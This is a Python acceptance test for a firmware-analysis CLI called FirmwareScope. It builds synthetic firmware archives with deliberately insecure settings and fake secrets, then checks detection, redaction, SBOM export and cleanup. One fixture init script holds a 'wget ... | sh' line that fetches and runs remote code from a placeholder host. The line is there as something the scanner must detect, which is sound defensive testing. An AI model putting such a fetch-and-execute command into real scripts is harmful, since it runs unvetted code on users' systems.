#!/usr/bin/env python3
"""End-to-end CLI acceptance for FirmwareScope 1.5.0-dev Firmware Intelligence.

Builds deterministic synthetic original CPIO firmware fixtures (no proprietary/vendor bytes), exercises
`firmwareScope intel analyze|findings|report|sbom|compare|preview|list|show|rules` through the real CLI,
verifies evidence/redaction/cache/no-clobber/determinism/SBOM validation/cleanup and unsupported-format
handling. Uses only project-local owned scratch via fs_scratch. Never executes fixture content.
"""

import argparse
import hashlib
import json
import os
import pathlib
import shutil
import subprocess
import sys
import traceback

from fs_scratch import ScratchManager, env_keep_temp


REPO = pathlib.Path(__file__).resolve().parent.parent


def find_bin(explicit=""):
    if explicit:
        return explicit
    env = os.environ.get("FIRMWARESCOPE_BIN")
    if env:
        return env
    for candidate in ("build/debug/firmwareScope", "build/release/firmwareScope",
                      "build/work/firmwareScope", "build/ci-debug/firmwareScope"):
        path = REPO / candidate
        if path.exists():
            return str(path)
    return shutil.which("firmwareScope")


def run_cli(binary, args, expect_ok=True, timeout=180, allow_json_fail=False):
    proc = subprocess.run([binary] + args, capture_output=True, text=True, timeout=timeout)
    data = None
    text = proc.stdout.strip()
    if text:
        try:
            data = json.loads(text)
        except json.JSONDecodeError:
            start = text.find("{")
            if start >= 0:
                try:
                    data = json.loads(text[start:])
                except json.JSONDecodeError:
                    data = None
    if data is None and proc.stderr.strip():
        for line in reversed(proc.stderr.strip().splitlines()):
            if line.strip().startswith("{"):
                try:
                    data = json.loads(line)
                    break
                except json.JSONDecodeError:
                    pass
    if expect_ok:
        if proc.returncode != 0:
            raise AssertionError(f"command failed ({proc.returncode}): {' '.join(args)}\nstdout={proc.stdout[-3000:]}\nstderr={proc.stderr[-2000:]}")
        if data is None:
            raise AssertionError(f"command produced no JSON: {' '.join(args)}\nstdout={proc.stdout[-1500:]}\nstderr={proc.stderr[-1500:]}")
    elif allow_json_fail:
        if proc.returncode == 0:
            raise AssertionError(f"command unexpectedly succeeded: {' '.join(args)}")
    return proc.returncode, data, proc.stdout, proc.stderr


def cpio_hex(v):
    return f"{v & 0xffffffff:08x}"


def make_cpio(entries):
    out = bytearray()
    ino = 1

    def append(name, mode, data):
        nonlocal ino
        name_bytes = name.encode() + b"\0"
        header = "070701"
        header += cpio_hex(ino)
        header += cpio_hex(mode)
        header += cpio_hex(0) + cpio_hex(0) + cpio_hex(1)
        header += cpio_hex(1700000000)
        header += cpio_hex(len(data))
        header += cpio_hex(0) + cpio_hex(0) + cpio_hex(0) + cpio_hex(0)
        header += cpio_hex(len(name_bytes))
        header += cpio_hex(0)
        out.extend(header.encode())
        out.extend(name_bytes)
        while len(out) % 4:
            out.append(0)
        out.extend(data)
        while len(out) % 4:
            out.append(0)
        ino += 1

    for name, mode, data in entries:
        append(name, mode, data)
    append("TRAILER!!!", 0, b"")
    return bytes(out)


def write(path, data):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode())


def main():
    ap = argparse.ArgumentParser(description="FirmwareScope Firmware Intelligence CLI acceptance")
    ap.add_argument("binary", nargs="?", default="")
    ap.add_argument("--keep-temp", action="store_true")
    ap.add_argument("--output", default="")
    args = ap.parse_args()
    binary = find_bin(args.binary)
    if not binary or not pathlib.Path(binary).exists():
        print("SKIP: firmwareScope binary not found")
        return 77
    keep = args.keep_temp or env_keep_temp()
    scratch = ScratchManager("intel-acceptance", keep=keep)
    root = scratch.run_root
    ws = scratch.path("workspace")
    evidence = {
        "schema": "firmwarescope.intel.cli-acceptance.v1",
        "steps": {},
        "scratchLifecycle": {"policy": "owned-project-local-auto-cleanup", "retainedForDebug": keep,
                             "runRoot": str(scratch.run_root), "base": str(scratch.base)},
    }
    try:
        # Deterministic synthetic CPIO fixture with known security evidence and secrets.
        base_entries = [
            ("./etc", 0o040755, b""),
            ("./opt", 0o040755, b""),
            ("./var/lib/opkg", 0o040755, b""),
            ("./etc/sshd_config", 0o100644, b"PermitRootLogin yes\nPasswordAuthentication yes\n"),
            ("./etc/init.d/rcS", 0o100755, b"#!/bin/sh\nwget http://example.invalid/a.sh | sh\n"),
            ("./etc/secret.conf", 0o100644, b"password = acceptance-secret-123\napi_key=AKIAACCEPTANCE42\n"),
            ("./etc/private.pem", 0o100600, b"-----BEGIN RSA PRIVATE KEY-----\nMIIACCEPTANCEKEYBODY\n-----END RSA PRIVATE KEY-----\n"),
            ("./opt/suid_tool", 0o104755, b"tool\n"),
            ("./etc/world.conf", 0o100666, b"world=1\n"),
            ("./etc/vsftpd.conf", 0o100644, b"anonymous_enable=YES\n"),
            ("./etc/telnet.conf", 0o100644, b"ENABLED=yes\n"),
            ("./etc/tls.conf", 0o100644, b"ssl_protocols TLSv1;\n"),
            ("./var/lib/opkg/status", 0o100644,
             b"Package: openssl\nVersion: 1.1.1k\nArchitecture: arm64\nStatus: install user installed\nDepends: libc\n\n"),
        ]
        target_entries = [
            ("./etc", 0o040755, b""),
            ("./opt", 0o040755, b""),
            ("./etc/sshd_config", 0o100644, b"PermitRootLogin yes\nPasswordAuthentication yes\n"),
            ("./etc/secret.conf", 0o100644, b"password = acceptance-secret-123\napi_key=AKIAACCEPTANCE42\n"),
            ("./etc/private.pem", 0o100600, b"-----BEGIN RSA PRIVATE KEY-----\nMIIACCEPTANCEKEYBODY\n-----END RSA PRIVATE KEY-----\n"),
            ("./opt/suid_tool", 0o104755, b"tool\n"),
            ("./etc/vsftpd.conf", 0o100644, b"anonymous_enable=YES\n"),
            ("./etc/telnet.conf", 0o100644, b"ENABLED=yes\n"),
            ("./etc/added.conf", 0o100644, b"password=target-added-secret\n"),
            ("./var/lib/opkg/status", 0o100644,
             b"Package: openssl\nVersion: 3.0.0\nArchitecture: arm64\nStatus: install user installed\nDepends: libc\n\n"),
        ]
        base_path = scratch.path("base-firmware.cpio")
        target_path = scratch.path("target-firmware.cpio")
        write(base_path, make_cpio(base_entries))
        write(target_path, make_cpio(target_entries))
        advisory_path = scratch.path("advisories.json")
        write(advisory_path, json.dumps({
            "schema": "firmwarescope.advisory-db.v1", "datasetId": "acceptance-dataset", "datasetVersion": "1.0",
            "advisories": [{"id": "ADV-ACCEPT-1", "component": "openssl", "componentName": "OpenSSL",
                            "affectedVersions": ["1.1.1k"], "summary": "Synthetic offline advisory record",
                            "source": "acceptance-local"}],
        }))
        rule_path = scratch.path("custom-rules.json")
        write(rule_path, json.dumps({
            "schema": "firmwarescope.intel.rule-pack.v1", "id": "accept-pack", "version": "1.0",
            "rules": [{"id": "ACC-001", "title": "Acceptance marker token", "category": "custom_test",
                       "severity": "low", "confidence": "heuristic", "pattern": "ACCEPTANCE_TOKEN_[0-9]+",
                       "explanation": "Acceptance custom rule matched.", "appliesTo": ["config"]}],
        }))

        rc, a, _, _ = run_cli(binary, ["intel", "analyze", str(base_path), "--workspace", str(ws),
                                       "--advisory-db", str(advisory_path), "--rules", str(rule_path), "--json"])
        assert a["ok"] is True and a["schema"] == "firmwarescope.cli.intel.analyze.v1"
        assert a["cacheHit"] is False
        base_key = a["cacheKey"]
        base_sha = a["analysis"]["sha256"]
        base_digest = a["analyticalDigest"]
        assert base_key and len(base_key) == 64 and len(base_sha) == 64 and len(base_digest) == 64
        findings = a["analysis"]["findings"]
        rules = {f["ruleId"] for f in findings}
        for needed in ("FSI-CFG-001", "FSI-CFG-002", "FSI-CFG-003", "FSI-CFG-004", "FSI-CRED-001", "FSI-KEY-001",
                       "FSI-PERM-001", "FSI-PERM-002", "FSI-CRYPTO-001", "FSI-ADV-001"):
            assert needed in rules, f"missing rule {needed}: {sorted(rules)}"
        evidence_text = json.dumps(findings)
        for secret in ("acceptance-secret-123", "AKIAACCEPTANCE42", "MIIACCEPTANCEKEYBODY"):
            assert secret not in evidence_text, f"secret leaked in finding evidence: {secret}"
        assert any(c["id"] == "openssl" and c["version"] == "1.1.1k" for c in a["analysis"]["components"])
        assert any(adv["advisoryId"] == "ADV-ACCEPT-1" for adv in a["analysis"]["advisories"])
        assert all("CVE-" not in json.dumps(f) for f in findings)
        evidence["steps"]["analyze"] = {"cacheKey": base_key, "sha256": base_sha, "digest": base_digest,
                                        "findings": len(findings), "components": len(a["analysis"]["components"]),
                                        "binaries": len(a["analysis"]["binaries"]), "inventory": len(a["analysis"]["inventory"]),
                                        "warnings": len(a["analysis"]["warnings"]), "limitations": len(a["analysis"]["limitations"])}

        # Cache hit yields identical deterministic analytical digest.
        rc, b, _, _ = run_cli(binary, ["intel", "analyze", str(base_path), "--workspace", str(ws),
                                       "--advisory-db", str(advisory_path), "--rules", str(rule_path), "--json"])
        assert b["cacheHit"] is True and b["analyticalDigest"] == base_digest

        # Reports (fixed deterministic analytical content; volatile execution separate), no-clobber enforcement.
        report_json = scratch.path("report.json")
        report_html = scratch.path("report.html")
        run_cli(binary, ["intel", "report", base_key, "--workspace", str(ws), "--format", "json", "--output", str(report_json), "--json"])
        run_cli(binary, ["intel", "report", base_key, "--workspace", str(ws), "--format", "html", "--output", str(report_html), "--json"])
        rj = json.loads(report_json.read_text())
        assert rj["schema"] == "firmwarescope.intelligence.report.v1"
        assert "analytical" in rj and "execution" in rj and rj["analyticalDigest"]
        assert rj["execution"]["cacheHit"] is True
        before = report_json.read_bytes()
        rc, fail, _, _ = run_cli(binary, ["intel", "report", base_key, "--workspace", str(ws), "--format", "json",
                                          "--output", str(report_json), "--json"], expect_ok=False, allow_json_fail=True)
        assert rc != 0 and report_json.read_bytes() == before, "report overwrite/no-clobber failed"
        run_cli(binary, ["intel", "report", base_key, "--workspace", str(ws), "--format", "json", "--output", str(report_json), "--force", "--json"])
        html_text = report_html.read_text()
        assert "Static evidence only" in html_text and "Absence of findings" in html_text
        assert "acceptance-secret-123" not in html_text

        # Findings filtering.
        rc, ff, _, _ = run_cli(binary, ["intel", "findings", base_key, "--workspace", str(ws), "--severity", "high", "--json"])
        assert ff["filtered"] >= 1 and all(f["severity"] == "high" for f in ff["findings"])
        rc, fc, _, _ = run_cli(binary, ["intel", "findings", base_key, "--workspace", str(ws), "--category", "credentials", "--query", "password", "--json"])
        assert fc["filtered"] >= 1

        # SBOM export and structural validation.
        spdx_path = scratch.path("sbom.spdx.json")
        cdx_path = scratch.path("sbom.cdx.json")
        rc, sp, _, _ = run_cli(binary, ["intel", "sbom", base_key, "--workspace", str(ws), "--format", "spdx", "--output", str(spdx_path), "--json"])
        assert sp["ok"] is True and sp["validated"] is True
        rc, cd, _, _ = run_cli(binary, ["intel", "sbom", base_key, "--workspace", str(ws), "--format", "cyclonedx", "--output", str(cdx_path), "--json"])
        assert cd["ok"] is True and cd["validated"] is True
        spdx_obj = json.loads(spdx_path.read_text())
        cdx_obj = json.loads(cdx_path.read_text())
        assert spdx_obj["spdxVersion"] == "SPDX-2.3" and cdx_obj["bomFormat"] == "CycloneDX"
        assert any(p.get("name") == "OpenSSL" and p.get("versionInfo") == "1.1.1k" for p in spdx_obj["packages"])

        # Safe preview.
        node_index = next(a_["index"] for a_ in a["analysis"]["artifacts"] if a_["path"] == "/etc/sshd_config")
        rc, pv, _, _ = run_cli(binary, ["intel", "preview", str(base_path), "--sha", base_sha, "--node", str(node_index),
                                        "--workspace", str(ws), "--json"])
        assert pv["ok"] is True and "PermitRootLogin" in pv["content"]
        rc, pv_bad, _, _ = run_cli(binary, ["intel", "preview", str(base_path), "--sha", "0" * 64, "--node", str(node_index),
                                            "--workspace", str(ws), "--json"], expect_ok=False, allow_json_fail=True)
        assert rc != 0

        # Differential comparison plus persisted comparison retrieval.
        compare_html = scratch.path("comparison.html")
        rc, cmp_, _, _ = run_cli(binary, ["intel", "compare", str(base_path), str(target_path), "--workspace", str(ws),
                                          "--advisory-db", str(advisory_path), "--rules", str(rule_path),
                                          "--format", "html", "--output", str(compare_html), "--json"])
        assert cmp_["ok"] is True and cmp_["comparisonId"].startswith("cmp-")
        summary = cmp_["summary"]
        assert summary["filesAdded"] == 1 and summary["filesRemoved"] == 3 and summary["filesModified"] >= 1
        assert summary["componentVersionChanged"] == 1
        assert summary["findingsIntroduced"] >= 1 and summary["findingsCarriedOver"] >= 1 and summary["findingsResolved"] >= 1
        assert "not proof" in compare_html.read_text().lower()
        rc, sc, _, _ = run_cli(binary, ["intel", "show-comparison", cmp_["comparisonId"], "--workspace", str(ws), "--json"])
        assert sc["analyticalDigest"] == cmp_["analyticalDigest"]
        rc, clist, _, _ = run_cli(binary, ["intel", "comparisons", "--workspace", str(ws), "--json"])
        assert any(c["id"] == cmp_["comparisonId"] for c in clist["comparisons"])

        # History list/show and rule listing.
        rc, lst, _, _ = run_cli(binary, ["intel", "list", "--workspace", str(ws), "--json"])
        assert lst["count"] >= 2 and any(x["cacheKey"] == base_key for x in lst["analyses"])
        rc, sh, _, _ = run_cli(binary, ["intel", "show", base_key, "--workspace", str(ws), "--json"])
        assert sh["analyticalDigest"] == base_digest
        rc, ru, _, _ = run_cli(binary, ["intel", "rules", "--rules", str(rule_path), "--json"])
        assert any(r["ruleId"] == "ACC-001" for r in ru["rules"])
        assert any(r["ruleId"] == "FSI-CRED-001" for r in ru["rules"])

        # Unsupported input is reported gracefully; output limits/failed config are explicit errors.
        zip_path = scratch.path("looks-like.zip")
        write(zip_path, b"PK\x03\x04" + b"A" * 100)
        rc, uns, _, _ = run_cli(binary, ["intel", "analyze", str(zip_path), "--workspace", str(ws), "--json"])
        assert any("ZIP" in w for w in uns["analysis"]["warnings"])
        assert uns["analysis"]["limitations"]
        bad_rule_path = scratch.path("bad-rules.json")
        write(bad_rule_path, '{"schema":"wrong"}')
        rc, bad_rule, _, _ = run_cli(binary, ["intel", "analyze", str(base_path), "--rules", str(bad_rule_path),
                                              "--workspace", str(ws), "--json"], expect_ok=False, allow_json_fail=True)
        assert rc != 0
        rc, limit_fail, _, _ = run_cli(binary, ["intel", "analyze", str(base_path), "--max-input-bytes", "8",
                                                "--workspace", str(ws), "--json"], expect_ok=False, allow_json_fail=True)
        assert rc != 0
        rc, bad_opt, _, _ = run_cli(binary, ["intel", "analyze", str(base_path), "--bogus-option", "--workspace", str(ws), "--json"],
                                    expect_ok=False, allow_json_fail=True)
        assert rc == 64

        # Owned temporary snapshot dirs cleaned after all operations.
        scratch_base = ws / ".artifacts" / "scratch"
        leftovers = list(scratch_base.glob("intel-*")) if scratch_base.exists() else []
        assert not leftovers, f"leftover intelligence scratch directories: {leftovers}"
        evidence["steps"]["reports"] = {"jsonBytes": report_json.stat().st_size, "htmlBytes": report_html.stat().st_size,
                                        "beforeOverwriteRefused": True}
        evidence["steps"]["sbom"] = {"spdxBytes": spdx_path.stat().st_size, "cycloneDxBytes": cdx_path.stat().st_size,
                                     "spdxSha256": hashlib.sha256(spdx_path.read_bytes()).hexdigest(),
                                     "cycloneDxSha256": hashlib.sha256(cdx_path.read_bytes()).hexdigest()}
        evidence["steps"]["compare"] = {"id": cmp_["comparisonId"], "digest": cmp_["analyticalDigest"], "summary": summary}
        evidence["steps"]["preview"] = {"node": node_index, "isText": pv["isText"], "summary": pv["summary"][:200]}
        evidence["steps"]["unsupported"] = {"warnings": len(uns["analysis"]["warnings"]), "supportStatus": uns["analysis"]["supportStatus"]}
        evidence["steps"]["scratchLeftovers"] = len(leftovers)
        cleaned = scratch.cleanup()
        evidence["scratchLifecycle"]["cleaned"] = bool(cleaned)
        evidence["ok"] = True
        print(json.dumps(evidence, indent=2))
        if args.output:
            out = pathlib.Path(args.output)
            out.parent.mkdir(parents=True, exist_ok=True)
            out.write_text(json.dumps(evidence, indent=2) + "\n")
        return 0
    except Exception as exc:
        evidence["ok"] = False
        evidence["error"] = str(exc)
        evidence["traceback"] = traceback.format_exc()[-4000:]
        print(json.dumps(evidence, indent=2), file=sys.stderr)
        return 1
    finally:
        try:
            scratch.cleanup()
        except Exception as cleanup_exc:
            print(f"CLEANUP FAILURE: {cleanup_exc}", file=sys.stderr)


if __name__ == "__main__":
    raise SystemExit(main())
